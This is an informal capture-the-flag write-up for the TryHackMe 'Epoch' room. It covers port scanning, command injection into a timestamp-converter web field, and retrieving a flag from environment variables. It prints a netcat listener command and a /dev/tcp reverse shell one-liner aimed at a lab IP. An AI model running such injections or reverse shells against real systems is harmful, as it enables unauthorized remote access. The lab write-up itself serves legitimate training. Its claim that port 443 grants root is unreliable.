# TryHackMe: Epoch Write-Up

* **Room:** [Epoch](https://tryhackme.com/room/epoch)
* **Target IP:** `10.49.178.184`
* **Attacker IP (AttackBox):** `10.49.116.155`
* **Difficulty:** Easy
* **Focus:** Command Injection, Environment Variables

---

## 1. Enumeration

### Nmap Scan
Scanning the target machine from the AttackBox (`10.49.116.155`) to identify open ports and services:

```
nmap -sV 10.49.178.184
```
by scanning we get:
22/tcp — OpenSSH
80/tcp — HTTP (Unix Epoch timestamp converter web app)
and we go to the http port and you see “Epoch to UTC convertor” bar where we can use rev shell cuz using gobuster we didnt find anything
## 2. Using rev shell 
In terminal use 
```
sudo nc -lvnp 443 (we use 443 port cuz we need to go to the root acc)
```
in epoch bar search 
```
sh -i >& /dev/tcp/10.49.116.155/443 0>&1
```
to execute rev shell 

##3. Getting the flag 
the room hint was:  ''The developer likes to store data in environment variables, can you find anything of interest there?''
so it tells us to use to use cmd 'printenv' to check the environment in terminal 

## AND BOOM WE GET THE FLAG THANK YOU 
